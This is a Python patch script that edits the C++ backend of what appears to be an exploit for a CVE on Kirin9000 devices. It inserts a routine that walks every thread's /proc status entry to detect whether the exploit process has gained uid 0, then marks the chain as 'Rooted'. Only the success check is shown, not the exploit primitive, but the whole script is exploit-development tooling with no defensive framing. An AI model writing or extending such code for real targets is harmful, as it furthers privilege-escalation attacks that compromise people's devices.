#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Extend GLK_L5_SELF: after the cred write, scan /proc/self/task/<tid>/status for
every thread of this process and report which (if any) became uid 0.  The leader
view alone cannot see a per-thread cred change."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

OLD = '''                if (self_uid() == 0) {
                    pr_success("L5 self: EXPLOIT PROCESS IS uid 0 AND ALIVE\\n");
                    chain.ever_rooted = 1;
                    return VictimRound::Rooted;
                }'''
NEW = '''                /* A per-thread cred change is invisible in /proc/self/status,
                 * so sweep every thread of this process. */
                long rooted_tid = -1;
                DIR *td = opendir("/proc/self/task");
                if (td != nullptr) {
                    struct dirent *de = nullptr;
                    while ((de = readdir(td)) != nullptr) {
                        if (de->d_name[0] < '0' || de->d_name[0] > '9') continue;
                        char tp[64];
                        (void) snprintf(tp, sizeof(tp), "/proc/self/task/%s/status",
                                        de->d_name);
                        char tb[512] = {0};
                        const int tf = open(tp, O_RDONLY | O_CLOEXEC);
                        if (tf < 0) continue;
                        const ssize_t tg = read(tf, tb, sizeof(tb) - 1);
                        close(tf);
                        if (tg <= 0) continue;
                        const char *tu = strstr(tb, "\\nUid:");
                        if (tu == nullptr) continue;
                        const long uu = strtol(tu + 5, nullptr, 10);
                        pr_info("L5 self: tid=%s uid=%ld\\n", de->d_name, uu);
                        if (uu == 0) rooted_tid = strtol(de->d_name, nullptr, 10);
                    }
                    closedir(td);
                }
                if (rooted_tid > 0 || self_uid() == 0) {
                    pr_success("L5 self: A THREAD OF THIS PROCESS IS uid 0 "
                               "(tid=%ld) AND THE PROCESS IS ALIVE\\n", rooted_tid);
                    chain.ever_rooted = 1;
                    return VictimRound::Rooted;
                }'''
assert OLD in s
s = s.replace(OLD, NEW, 1)

OLD_INC = '#include <csignal>'
NEW_INC = '#include <csignal>\n#include <dirent.h>'
if '#include <dirent.h>' not in s:
    assert OLD_INC in s
    s = s.replace(OLD_INC, NEW_INC, 1)

io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('per-thread uid sweep added')
